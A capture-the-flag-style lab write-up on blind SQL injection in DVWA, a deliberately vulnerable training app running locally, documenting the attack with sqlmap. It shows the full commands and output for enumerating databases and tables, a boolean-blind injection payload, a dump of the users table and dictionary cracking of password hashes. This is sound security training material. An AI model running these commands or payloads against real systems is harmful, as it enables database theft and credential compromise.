# DVWA - Blind SQL Injection

This lab is the exact same as [SQL Injection](./SQL_Injection.md), except that the application doesn't return database errors or data directly. 

## Initial Setup

- Started the web applicaition via Docker
- Set the security level to **Low**.

## All Security Levels

![alt text](pics/bsqli_lowSec1.png)

For a given input, the application simply returns whether or not that 'user' exists in the database (a true/false statement). Thus, while it is harder to get info out of the datbase, it is not impossible. We would simply inject SQL and then interpret the returned true/false. However, this is time consuming, so we automate this process using `sqlmap` and Burp Suite. We simply intercept the request with Burp, save it, and pass it to `sqlmap`.

> This method basically works de factor for each security level (except impossible), since `sqlmap` automatically parses the URL, the Cookie, and the injection point from the file. The high security level (where the injection point is inside the Cookie header) does require the `--level 2` parameter so that Cookies are included in the attack scope. 

First, we enumerate the available databases on the target system using the `--dbs` flag:

```
(base) dman4703@DMAN:~/DVWA-PenTest-Labs/Lab_Documentation$ sqlmap -r request.txt --dbms=mysql --technique=B --string="User ID exists" --flush-session --dbs
        ___
       __H__
 ___ ___[']_____ ___ ___  {1.6.4#stable}
|_ -| . [,]     | .'| . |
|___|_  [(]_|_|_|__,|  _|
      |_|V...       |_|   https://sqlmap.org

[!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is illegal. It is the end user's responsibility to obey all applicable local, state and federal laws. Developers assume no liability and are not responsible for any misuse or damage caused by this program

[*] starting @ 20:49:54 /2026-02-11/

[20:49:54] [INFO] parsing HTTP request from 'request.txt'
[20:49:55] [INFO] flushing session file
[20:49:55] [INFO] testing connection to the target URL
[20:49:55] [INFO] testing if the provided string is within the target URL page content
[20:49:55] [INFO] testing if GET parameter 'id' is dynamic
[20:49:55] [INFO] GET parameter 'id' appears to be dynamic
[20:49:55] [WARNING] heuristic (basic) test shows that GET parameter 'id' might not be injectable
[20:49:55] [INFO] testing for SQL injection on GET parameter 'id'
[20:49:55] [INFO] testing 'AND boolean-based blind - WHERE or HAVING clause'
[20:49:56] [INFO] GET parameter 'id' appears to be 'AND boolean-based blind - WHERE or HAVING clause' injectable
[20:49:56] [INFO] checking if the injection point on GET parameter 'id' is a false positive
GET parameter 'id' is vulnerable. Do you want to keep testing the others (if any)? [y/N]
sqlmap identified the following injection point(s) with a total of 19 HTTP(s) requests:
---
Parameter: id (GET)
    Type: boolean-based blind
    Title: AND boolean-based blind - WHERE or HAVING clause
    Payload: id=1' AND 8161=8161 AND 'DWya'='DWya&Submit=Submit
---
[20:50:05] [INFO] testing MySQL
[20:50:05] [INFO] confirming MySQL
[20:50:05] [INFO] the back-end DBMS is MySQL
web server operating system: Linux Debian
web application technology: PHP 8.5.2, Apache 2.4.66
back-end DBMS: MySQL >= 5.0.0 (MariaDB fork)
[20:50:05] [INFO] fetching database names
[20:50:05] [INFO] fetching number of databases
[20:50:05] [WARNING] running in a single-thread mode. Please consider usage of option '--threads' for faster data retrieval
[20:50:05] [INFO] retrieved: 2
[20:50:05] [INFO] retrieved: information_schema
[20:50:06] [INFO] retrieved: dvwa
available databases [2]:
[*] dvwa
[*] information_schema

[20:50:06] [WARNING] HTTP error codes detected during run:
404 (Not Found) - 85 times
[20:50:06] [INFO] fetched data logged to text files under '/home/dman4703/.local/share/sqlmap/output/localhost'
[20:50:06] [WARNING] your sqlmap version is outdated

[*] ending @ 20:50:06 /2026-02-11/

(base) dman4703@DMAN:~/DVWA-PenTest-Labs/Lab_Documentation$
```

Next, we enumerate the tables within the dvwa database using the `--tables` flag:

```
(base) dman4703@DMAN:~/DVWA-PenTest-Labs/Lab_Documentation$ sqlmap -r request.txt --dbms=mysql -D dvwa --tables
        ___
       __H__
 ___ ___[']_____ ___ ___  {1.6.4#stable}
|_ -| . [(]     | .'| . |
|___|_  [.]_|_|_|__,|  _|
      |_|V...       |_|   https://sqlmap.org

[!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is illegal. It is the end user's responsibility to obey all applicable local, state and federal laws. Developers assume no liability and are not responsible for any misuse or damage caused by this program

[*] starting @ 20:51:43 /2026-02-11/

[20:51:43] [INFO] parsing HTTP request from 'request.txt'
[20:51:43] [INFO] testing connection to the target URL
[20:51:43] [INFO] checking if the target is protected by some kind of WAF/IPS
sqlmap resumed the following injection point(s) from stored session:
---
Parameter: id (GET)
    Type: boolean-based blind
    Title: AND boolean-based blind - WHERE or HAVING clause
    Payload: id=1' AND 8161=8161 AND 'DWya'='DWya&Submit=Submit
---
[20:51:43] [INFO] testing MySQL
[20:51:43] [INFO] confirming MySQL
[20:51:43] [INFO] the back-end DBMS is MySQL
web server operating system: Linux Debian
web application technology: Apache 2.4.66, PHP 8.5.2
back-end DBMS: MySQL >= 5.0.0 (MariaDB fork)
[20:51:43] [INFO] fetching tables for database: 'dvwa'
[20:51:43] [INFO] fetching number of tables for database 'dvwa'
[20:51:43] [WARNING] running in a single-thread mode. Please consider usage of option '--threads' for faster data retrieval
[20:51:43] [INFO] retrieved: 4
[20:51:44] [INFO] retrieved: users
[20:51:44] [INFO] retrieved: guestbook
[20:51:45] [INFO] retrieved: security_log
[20:51:45] [INFO] retrieved: access_log
Database: dvwa
[4 tables]
+--------------+
| access_log   |
| guestbook    |
| security_log |
| users        |
+--------------+

[20:51:46] [WARNING] HTTP error codes detected during run:
404 (Not Found) - 129 times
[20:51:46] [INFO] fetched data logged to text files under '/home/dman4703/.local/share/sqlmap/output/localhost'
[20:51:46] [WARNING] your sqlmap version is outdated

[*] ending @ 20:51:46 /2026-02-11/

(base) dman4703@DMAN:~/DVWA-PenTest-Labs/Lab_Documentation$
```

Finally, we dump the users table and use sqlmap's built-in cracking capability to reveal the plaintext passwords:

```
(base) dman4703@DMAN:~/DVWA-PenTest-Labs/Lab_Documentation$ sqlmap -r request.txt --dbms=mysql -D dvwa -T users --dump
        ___
       __H__
 ___ ___[)]_____ ___ ___  {1.6.4#stable}
|_ -| . [,]     | .'| . |
|___|_  ["]_|_|_|__,|  _|
      |_|V...       |_|   https://sqlmap.org

[!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is illegal. It is the end user's responsibility to obey all applicable local, state and federal laws. Developers assume no liability and are not responsible for any misuse or damage caused by this program

[*] starting @ 20:52:21 /2026-02-11/

[20:52:21] [INFO] parsing HTTP request from 'request.txt'
[20:52:21] [INFO] testing connection to the target URL
sqlmap resumed the following injection point(s) from stored session:
---
Parameter: id (GET)
    Type: boolean-based blind
    Title: AND boolean-based blind - WHERE or HAVING clause
    Payload: id=1' AND 8161=8161 AND 'DWya'='DWya&Submit=Submit
---
[20:52:22] [INFO] testing MySQL
[20:52:22] [INFO] confirming MySQL
[20:52:22] [INFO] the back-end DBMS is MySQL
web server operating system: Linux Debian
web application technology: Apache 2.4.66, PHP 8.5.2
back-end DBMS: MySQL >= 5.0.0 (MariaDB fork)
[20:52:22] [INFO] fetching columns for table 'users' in database 'dvwa'
[20:52:22] [WARNING] running in a single-thread mode. Please consider usage of option '--threads' for faster data retrieval
[20:52:22] [INFO] retrieved: 10
[20:52:22] [INFO] retrieved: user_id
[20:52:23] [INFO] retrieved: first_name
[20:52:23] [INFO] retrieved: last_name
[20:52:24] [INFO] retrieved: user
[20:52:24] [INFO] retrieved: password
[20:52:24] [INFO] retrieved: avatar
[20:52:25] [INFO] retrieved: last_login
[20:52:25] [INFO] retrieved: failed_login
[20:52:26] [INFO] retrieved: role
[20:52:26] [INFO] retrieved: account_enabled
[20:52:27] [INFO] fetching entries for table 'users' in database 'dvwa'
[20:52:27] [INFO] fetching number of entries for table 'users' in database 'dvwa'
[20:52:27] [INFO] retrieved: 5
[20:52:27] [INFO] retrieved: admin
[20:52:27] [INFO] retrieved: 1
[20:52:27] [INFO] retrieved: /hackable/users/admin.jpg
[20:52:29] [INFO] retrieved: 0
[20:52:29] [INFO] retrieved: admin
[20:52:29] [INFO] retrieved: 2026-02-08 21:11:45
[20:52:30] [INFO] retrieved: admin
[20:52:30] [INFO] retrieved: 5f4dcc3b5aa765d61d8327deb882cf99
[20:52:32] [INFO] retrieved: admin
[20:52:32] [INFO] retrieved: 1
[20:52:32] [INFO] retrieved: smithy
[20:52:32] [INFO] retrieved: 1
[20:52:32] [INFO] retrieved: /hackable/users/smithy.jpg
[20:52:33] [INFO] retrieved: 0
[20:52:34] [INFO] retrieved: Bob
[20:52:34] [INFO] retrieved: 2026-02-08 21:11:45
[20:52:35] [INFO] retrieved: Smith
[20:52:35] [INFO] retrieved: 5f4dcc3b5aa765d61d8327deb882cf99
[20:52:36] [INFO] retrieved: user
[20:52:37] [INFO] retrieved: 5
[20:52:37] [INFO] retrieved: 1337
[20:52:37] [INFO] retrieved: 1
[20:52:37] [INFO] retrieved: /hackable/users/1337.jpg
[20:52:38] [INFO] retrieved: 0
[20:52:38] [INFO] retrieved: Hack
[20:52:39] [INFO] retrieved: 2026-02-08 21:11:45
[20:52:39] [INFO] retrieved: Me
[20:52:40] [INFO] retrieved: 8d3533d75ae2c3966d7e0d4fcc69216b
[20:52:41] [INFO] retrieved: user
[20:52:41] [INFO] retrieved: 3
[20:52:41] [INFO] retrieved: pablo
[20:52:42] [INFO] retrieved: 1
[20:52:42] [INFO] retrieved: /hackable/users/pablo.jpg
[20:52:43] [INFO] retrieved: 0
[20:52:43] [INFO] retrieved: Pablo
[20:52:43] [INFO] retrieved: 2026-02-08 21:11:45
[20:52:44] [INFO] retrieved: Picasso
[20:52:44] [INFO] retrieved: 0d107d09f5bbe40cade3de5c71e9e9b7
[20:52:46] [INFO] retrieved: user
[20:52:46] [INFO] retrieved: 4
[20:52:46] [INFO] retrieved: smithy
[20:52:46] [INFO] retrieved: 1
[20:52:46] [INFO] retrieved: /hackable/users/smithy.jpg
[20:52:48] [INFO] retrieved: 0
[20:52:48] [INFO] retrieved: Bob
[20:52:48] [INFO] retrieved: 2026-02-08 21:11:45
[20:52:49] [INFO] retrieved: Smith
[20:52:49] [INFO] retrieved: 5f4dcc3b5aa765d61d8327deb882cf99
[20:52:50] [INFO] retrieved: user
[20:52:51] [INFO] retrieved: 5
[20:52:51] [INFO] recognized possible password hashes in column 'password'
do you want to store hashes to a temporary file for eventual further processing with other tools [y/N]
do you want to crack them via a dictionary-based attack? [Y/n/q] Y
[20:53:17] [INFO] using hash method 'md5_generic_passwd'
what dictionary do you want to use?
[1] default dictionary file '/usr/share/sqlmap/data/txt/wordlist.tx_' (press Enter)
[2] custom dictionary file
[3] file with list of dictionary files
>
[20:53:27] [INFO] using default dictionary
do you want to use common password suffixes? (slow!) [y/N]
[20:53:35] [INFO] starting dictionary-based cracking (md5_generic_passwd)
[20:53:35] [INFO] starting 8 processes
[20:53:37] [INFO] cracked password 'charley' for hash '8d3533d75ae2c3966d7e0d4fcc69216b'
[20:53:39] [INFO] cracked password 'letmein' for hash '0d107d09f5bbe40cade3de5c71e9e9b7'
[20:53:40] [INFO] cracked password 'password' for hash '5f4dcc3b5aa765d61d8327deb882cf99'
Database: dvwa
Table: users
[5 entries]
+---------+-------+--------+----------------------------+---------------------------------------------+-----------+------------+---------------------+--------------+-----------------+
| user_id | role  | user   | avatar                     | password                                    | last_name | first_name | last_login          | failed_login | account_enabled |
+---------+-------+--------+----------------------------+---------------------------------------------+-----------+------------+---------------------+--------------+-----------------+
| 1       | admin | admin  | /hackable/users/admin.jpg  | 5f4dcc3b5aa765d61d8327deb882cf99 (password) | admin     | admin      | 2026-02-08 21:11:45 | 0            | 1               |
| 5       | user  | smithy | /hackable/users/smithy.jpg | 5f4dcc3b5aa765d61d8327deb882cf99 (password) | Smith     | Bob        | 2026-02-08 21:11:45 | 0            | 1               |
| 3       | user  | 1337   | /hackable/users/1337.jpg   | 8d3533d75ae2c3966d7e0d4fcc69216b (charley)  | Me        | Hack       | 2026-02-08 21:11:45 | 0            | 1               |
| 4       | user  | pablo  | /hackable/users/pablo.jpg  | 0d107d09f5bbe40cade3de5c71e9e9b7 (letmein)  | Picasso   | Pablo      | 2026-02-08 21:11:45 | 0            | 1               |
| 5       | user  | smithy | /hackable/users/smithy.jpg | 5f4dcc3b5aa765d61d8327deb882cf99 (password) | Smith     | Bob        | 2026-02-08 21:11:45 | 0            | 1               |
+---------+-------+--------+----------------------------+---------------------------------------------+-----------+------------+---------------------+--------------+-----------------+

[20:53:43] [INFO] table 'dvwa.users' dumped to CSV file '/home/dman4703/.local/share/sqlmap/output/localhost/dump/dvwa/users.csv'
[20:53:43] [WARNING] HTTP error codes detected during run:
404 (Not Found) - 2204 times
[20:53:43] [INFO] fetched data logged to text files under '/home/dman4703/.local/share/sqlmap/output/localhost'
[20:53:43] [WARNING] your sqlmap version is outdated

[*] ending @ 20:53:43 /2026-02-11/

(base) dman4703@DMAN:~/DVWA-PenTest-Labs/Lab_Documentation$
```